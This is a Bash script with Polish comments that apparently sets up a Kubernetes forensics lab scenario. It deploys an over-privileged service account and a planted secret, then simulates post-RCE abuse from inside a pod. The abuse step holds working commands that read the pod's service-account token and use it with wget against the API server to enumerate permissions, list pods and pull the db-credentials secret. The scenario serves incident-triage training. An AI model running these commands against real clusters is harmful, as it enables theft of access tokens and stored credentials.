#!/usr/bin/env bash
# Scenariusz 2: nadużycie service account (ATT&CK T1528 Steal Application Access Token,
# T1613 Container and Resource Discovery). Uruchamiane na HOŚCIE (stacja analityka).
#
# Przebieg:
#   deploy  — namespace, web-sa + nadmiarowy Role/RoleBinding, sekret-łup, pod aplikacji
#   abuse   — z wnętrza poda (symulacja RCE): odczyt tokenu SA, a następnie — z tym tokenem —
#             rozpoznanie uprawnień (SelfSubjectRulesReview), lista podów i kradzież sekretu
#   delete  — usuwa samego poda (np. zespół restartuje aplikację); potem drugi triage
#   clean   — usuwa namespace (UWAGA: przed usunięciem zrób triage!)
# Bez argumentu: deploy + abuse.
#
# Scenariusz uruchamiamy dwa razy: w fazie A (make phase-a) i w fazie B (make phase-b).
# Zebranie dowodów: make triage NS=$NS POD=$POD.
# shellcheck source=scenarios/lib.sh
source "$(dirname "$0")/../lib.sh"

NS=${NS:-apps}
POD=${POD:-webapp}
DIR=$(cd "$(dirname "$0")" && pwd)

deploy() {
  log "scenariusz 2: tworzę namespace $NS, web-sa z nadmiarowym Role, sekret i poda $POD"
  kubectl create namespace "$NS" --dry-run=client -o yaml | kubectl apply -f -
  kubectl apply -n "$NS" -f "$DIR/sa-rbac.yaml"
  kubectl apply -n "$NS" -f "$DIR/secret.yaml"
  kubectl apply -n "$NS" -f "$DIR/pod.yaml"
  kubectl wait -n "$NS" --for=condition=Ready "pod/$POD" --timeout=120s
  node=$(kubectl get pod -n "$NS" "$POD" -o jsonpath='{.spec.nodeName}')
  log "pod $POD działa na węźle: $node"
}

# Polecenia wykonywane WEWNĄTRZ poda (symulacja działań po RCE). Cały string jest w pojedynczych
# cudzysłowach, więc host niczego nie podstawia — zmienne ($KUBERNETES_SERVICE_HOST, $TOKEN, $KNS)
# rozwijają się dopiero w podzie. Do API idziemy busyboxowym wget z zamontowanym tokenem;
# wget wypisze na stderr notkę "TLS certificate validation not implemented" i połączy się mimo to
# (atakującego walidacja certyfikatu nie obchodzi).
# shellcheck disable=SC2016  # zmienne mają się rozwinąć w podzie, nie tutaj
attacker_cmds='
SA=/var/run/secrets/kubernetes.io/serviceaccount
API=https://$KUBERNETES_SERVICE_HOST:${KUBERNETES_SERVICE_PORT:-443}
echo "== kradnę token service accounta (T1528) =="
TOKEN=$(cat "$SA/token"); KNS=$(cat "$SA/namespace")
echo "namespace poda: $KNS; długość tokenu: $(printf %s "$TOKEN" | wc -c) B"
auth() { wget -q -O- --header "Authorization: Bearer $TOKEN" "$@"; }
echo
echo "--- rozpoznanie uprawnień: SelfSubjectRulesReview (T1613) ---"
auth --header "Content-Type: application/json" \
  --post-data "{\"kind\":\"SelfSubjectRulesReview\",\"apiVersion\":\"authorization.k8s.io/v1\",\"spec\":{\"namespace\":\"$KNS\"}}" \
  "$API/apis/authorization.k8s.io/v1/selfsubjectrulesreviews"
echo
echo "--- lista podów w namespace (T1613 discovery) ---"
auth "$API/api/v1/namespaces/$KNS/pods" | tr "," "\n" | grep "\"name\":" | head
echo
echo "--- kradzież sekretu db-credentials (payload; wartości base64) ---"
auth "$API/api/v1/namespaces/$KNS/secrets/db-credentials" | tr "," "\n" | grep -E "\"(username|password)\":"
echo
echo "== koniec =="
'

abuse() {
  log "scenariusz 2: z wnętrza poda kradnę token SA i odpytuję nim API servera"
  kubectl exec -n "$NS" "$POD" -- sh -c "$attacker_cmds"
  log "gotowe. Teraz: make triage NS=$NS POD=$POD, potem $0 delete i drugi triage"
}

delete_pod() {
  log "scenariusz 2: usuwam poda $POD (rutynowe działanie zespołu, bez wiedzy o incydencie)"
  kubectl delete pod -n "$NS" "$POD" --timeout=120s
  after_delete "$NS" "$POD"
}

clean() {
  warn "usuwam namespace $NS (z SA, Role, sekretem i podem) — rób to DOPIERO po triage"
  kubectl delete namespace "$NS" --ignore-not-found --wait=false
}

case ${1:-all} in
  deploy) deploy ;;
  abuse)  abuse ;;
  delete) delete_pod ;;
  clean)  clean ;;
  all)    deploy; abuse ;;
  *) echo "Użycie: $0 [deploy|abuse|delete|clean]" >&2; exit 2 ;;
esac
